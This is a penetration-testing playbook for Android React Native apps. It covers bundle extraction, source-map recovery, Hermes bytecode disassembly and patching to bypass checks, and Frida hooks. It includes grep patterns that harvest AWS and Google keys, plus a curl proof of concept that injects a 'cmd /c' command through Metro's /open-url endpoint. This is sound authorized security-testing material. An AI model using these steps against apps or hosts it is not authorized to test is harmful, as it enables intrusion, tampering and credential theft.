# React Native Application Analysis — Field Playbook

## Confirm the React Native Framework

**When to use:** First step on any Android APK that may be React Native, before touching static analysis tooling.

Preconditions: `unzip` and `file` available; write access to a scratch directory.

1. Copy the APK and give it a `.zip` extension:

```bash
cp com.example.apk example-apk.zip
unzip -qq example-apk.zip -d ReactNative
```

2. Enumerate candidate bundles:

```bash
find . -print | grep -i ".bundle$"
```

3. Confirm by inspecting the extracted asset: the JS payload is normally at `ReactNative/assets/index.android.bundle`. A `file` output of "Hermes JavaScript bytecode" means the JS is not stored as text (see Hermes sections).

## Extract an Android App Bundle to a Universal APK

**When to use:** Target is `.aab` instead of `.apk`, and you need the extracted JS bundle/manifest.

Preconditions: `bundletool.jar` (bundletool releases) and a JDK available; `unzip` present.

1. Build a universal APKS set:

```bash
java -jar bundletool.jar build-apks \
--bundle=app-release.aab \
--output=app.apks \
--mode=universal \
--overwrite
```

2. Extract the universal APK and then its assets:

```bash
unzip -p app.apks universal.apk > universal.apk
unzip -qq universal.apk -d ReactNative
ls ReactNative/assets/
```

3. Continue with the bundle located in `ReactNative/assets/`.

## Inspect the JavaScript Bundle

**When to use:** Bundle contains readable (possibly minified) JS.

Preconditions: bundle extracted from APK/AAB; `strings` available.

1. The bundle contains the application's full JS (UI logic, endpoints, config, sometimes inline secrets). Treat every string in it as attacker-visible.

2. Enumerate endpoints, backends, and third-party SDK fingerprints:

```bash
strings -n 6 index.android.bundle | grep -Ei "(api\.|graphql|/v1/|/v2/|socket|wss://|sentry\.io|bugsnag|appcenter|codepush|firebaseio\.com|amplify|aws)"
```

3. Firebase / Google API keys (heuristic):

```bash
strings -n 6 index.android.bundle | grep -Ei "(AIza[0-9A-Za-z_-]{35}|AIzaSy[0-9A-Za-z_-]{33})"
```

4. AWS access key IDs:

```bash
strings -n 6 index.android.bundle | grep -E "AKIA[0-9A-Z]{16}"
```

5. Expo / CodePush deployment keys:

```bash
strings -n 6 index.android.bundle | grep -Ei "(CodePush|codepush:\\/\\/|DeploymentKey)"
```

6. Sentry DSN:

```bash
strings -n 6 index.android.bundle | grep -Ei "(Sentry\.init|dsn\s*:)"
```

7. Also hunt for Microsoft App Center / CodePush deployment keys and Expo EAS Updates configuration (`expo-updates`, `expo.io`, signing certs).

8. If an over-the-air update framework is identified, test its trust boundary (signature verification of downloaded JS) before assuming the app's JS is fixed at install time.

## Split a Minified Bundle into Readable Modules

**When to use:** Minified single-file bundle makes navigation impractical; you need per-module output.

Preconditions: Node.js for `react-native-decompiler`; a bundle in Metro format (the RN default). Webpack-specific viewers apply only if the file is genuinely Webpack-bundled.

1. Run the decompiler against the bundle:

```bash
npx react-native-decompiler ./index.android.bundle ./decompiled
```

2. Confirm the tooling matches the bundle format: React Native normally uses Metro, not Webpack. Use a Webpack viewer (e.g. a local `spaceraccoon` webpack-exploder instance) only when the file is actually in Webpack format.

3. Verify results by loading the bundle and its matching `.map` in Chrome DevTools: create `index.html` next to the files, open it in Google Chrome, press `Command+Option+J` (OS X) or `Control+Shift+J` (Windows), and select "Sources". Working script + map load may reveal original files. Browser execution typically fails for RN bundles expecting RN globals — that failure is expected, not a dead end.

## Recover Source Maps

**When to use:** A sibling `index.android.bundle.map` (or `index.map`) is present — it may contain `sourcesContent`, i.e. unminified original source.

1. Locate the map next to the bundle:

```bash
find . -name "*.map" -o -name "*.bundle.map"
```

2. List the original module paths:

```bash
jq -r '.sources[]?' metro.map | head
```

3. Extract embedded sources and grep them for routes and secrets:

```bash
jq -r '.sourcesContent[]? | select(.)' metro.map | rg -n 'https?://|/api/|token|secret'
```

4. A source map without `sourcesContent` still yields module path names and identifier mappings — treat path names as an endpoint/feature inventory.

## Exposed Metro Development Server

**When to use:** Suspect a developer build or a developer host is reachable; the live bundle is often newer than the APK and may include `sourcesContent`.

Preconditions: authorized Metro host reachable on the network; `curl` and `jq` present. Note this is a developer-host exposure, not a property of every release APK.

1. Request the Android bundle and the matching map with **identical query parameters** (replace `index` if the project's entry point differs):

```bash
BASE=http://127.0.0.1:8081 # replace with the reachable Metro host
QUERY='platform=android&dev=true&minify=false'
curl -fsS "$BASE/index.bundle?$QUERY" -o metro.bundle
curl -fsS "$BASE/index.map?$QUERY" -o metro.map
jq -r '.sources[]?' metro.map | head
jq -r '.sourcesContent[]? | select(.)' metro.map | rg -n 'https?://|/api/|token|secret'
```

2. Validate every finding from the map against the running app and the backend before reporting — a map can contain dead code and stale config.

3. Test the CLI dev server's `/open-url` action for unsafe URL handling:

```bash
# Windows lab: observe the file on the Metro host, not in the HTTP response.
curl -X POST 'http://127.0.0.1:8081/open-url' \
-H 'Content-Type: application/json' \
-d '{"url":"cmd /c echo metro-test ^> c:\\temp\\metro-proof.txt"}'
```

Preconditions and caveats: affected `@react-native-community/cli-server-api` versions are **before 20.0.0**; the probe requires `C:\temp` to exist on the Windows host; a successful HTTP response alone does not prove execution — confirm the file on the host. Patched CLI versions validate the URL, and binding Metro to localhost limits remote exposure. Verify the resolved CLI dependency version and network reachability separately rather than assuming the installed app is vulnerable.

## Detect Hermes Bytecode

**When to use:** Bundle is not readable JS and you need to know which toolchain to use.

1. Identify the format and bytecode version:

```bash
file index.android.bundle
```

Expected form:

```
index.android.bundle: Hermes JavaScript bytecode, version 96
```

2. Choose tooling by version:

| Tool | Disassemble | Assemble | Notes |
|---|---|---|---|
| `hbctool` (original) | Yes | Yes | Only older HBC versions |
| `hbctool` forks | Yes | Yes | Practical option for mid-80s–96 |
| `hasmer` | Yes | WIP | Disassembly-focused |
| `hermes-dec` (`hermes-dec`/`hermes-dec`-style Rust tools) | Yes | No | Best for navigation and string dumps |
| `hermes_rs` | Library/API | — | Rust library, scriptable |
| `hbcdump` (in some Hermes releases) | Dump only | No | Requires building the matching Hermes version |

## Disassemble / Decompile Hermes Bytecode

**When to use:** Need logic-level visibility into a Hermes bundle (guards, feature flags, constants, strings).

1. Disassemble and reassemble with `hbctool` (only for supported HBC versions):

```bash
hbctool disasm ./index.android.bundle ./hasm_out
# ...edit ./hasm_out/**/*.hasm (e.g., change comparisons, constants, feature flags)...
hbctool asm ./hasm_out ./index.android.bundle
```

2. `hasmer` (disassembly):

```bash
hasmer disasm ./index.android.bundle -o hasm_out
```

3. `hermes-dec` pseudo-JS output:

```bash
hbc-disassembler ./index.android.bundle /tmp/my_output_file.hasm
hbc-decompiler ./index.android.bundle /tmp/my_output_file.js
```

4. For deeper analysis, build the exact Hermes version used to produce the bundle and use its `hbcdump` to dump functions, string tables, and bytecode.

## Patch JavaScript and Repackage (Non-Hermes)

**When to use:** Bundle is plain/minified JS and you need to alter app behavior (bypass a check, change a flag) for testing.

Preconditions: repackaging and re-signing tooling available; a valid signing keystore; `zip` installed.

1. Extract the APK contents (rename to `.zip` if needed) and edit the file at `assets/index.android.bundle` with any text editor.

2. Repack:

```bash
zip -r ../patched.apk *
```

3. Align and sign the APK with your test key using the standard Android signing procedure (zipalign + apksigner), then install on the test device.

## Patch Hermes Bytecode and Repackage

**When to use:** Hermes bundle, and the target check lives in bytecode (comparison, constant, feature flag).

Preconditions: an assembler whose supported bytecode version matches the bundle exactly; re-signing tooling.

1. Disassemble:

```bash
hbctool disasm assets/index.android.bundle ./hasm
```

2. Edit the guard or flag — e.g. replace a `LoadConstUInt8 0` with `1`, or redirect a conditional jump to bypass a check.

3. Reassemble:

```bash
hbctool asm ./hasm assets/index.android.bundle
```

4. Repack and re-sign:

```bash
zip -r ../patched.apk *
# Align/sign as usual (see Android signing section in HackTricks)
```

5. On format/version errors: the assembler must match the exact on-disk Hermes format — switch to an updated fork/alternative, or rebuild the matching Hermes tooling. `hermes-dec` cannot rebuild bytecode; it is navigation/string-dump only. `hasmer` assembly is still maturing — viable on recent bytecode, verify output loads in the app.

## Enable Dev Support in a Release Build (Frida)

**When to use:** Some builds ship the classes that make Dev Support togglable; you want the dev menu / inspector attached.

Preconditions: `frida` installed; USB/debuggable device or emulator with `frida-server` running; target package installed.

1. Save the script as `enable-dev.js` and spawn the app:

```bash
// frida -U -f com.target.app -l enable-dev.js
Java.perform(function(){
try {
var Host = Java.use('com.facebook.react.ReactNativeHost');
Host.getUseDeveloperSupport.implementation = function(){
return true; // force dev support
};
console.log('[+] Patched ReactNativeHost.getUseDeveloperSupport');
} catch (e) {
console.log('[-] Could not patch: ' + e);
}
});
```

2. Interpret results: in properly built release builds, `DevSupportManagerImpl` and related debug-only classes are stripped; flipping the flag can crash the app or do nothing. When it works, the dev menu becomes available and debuggers/inspectors (e.g. `react-native-debugger`) can attach.

3. Feasibility against a release-only target depends on which development classes and bundle metadata remain in the build — verify empirically rather than assuming.

## Network Interception

**When to use:** You need to observe/validate API traffic from the app under test.

Preconditions: test device with a user CA installed/trusted, or root for system-CA injection; proxy host reachable from device.

1. Android apps typically use OkHttp via React Native's Networking native module. Set a system proxy pointing to your intercepting host and trust the user CA (consult the "APK Network Security Config: Trust User CAs" and "Objection Tutorial" procedures for the exact trust bypass).

2. RN-specific angle: if Flipper was accidentally bundled into a release build, its Network plugin exposes requests/responses without a proxy — check for Flipper classes before setting up interception.

3. Check whether the APK pins certificates (network security config) before concluding that traffic is uninspectable; pinning must be evaluated against the specific API level and trust-anchor rules.

## Runtime BLE Protocol Discovery via Frida

**When to use:** Hermes bytecode blocks JS-level analysis of a proprietary BLE protocol; you need the actual frames.

Preconditions: `frida-server` on the device; Bluetooth permissions granted; the app actively talking to a GATT peripheral you are authorized to test.

1. Hook `android.bluetooth.BluetoothGatt` and `BluetoothGattCallback` to log writes, reads, and notifications.

2. Capture the app's transmitted command frames and responses to map the protocol, then reverse the challenge/response sequence offline.

3. Cross-check the recovered frames against the backend/endpoint the app contacts; the BLE layer is often only a transport for the same API surface found in the JS bundle.
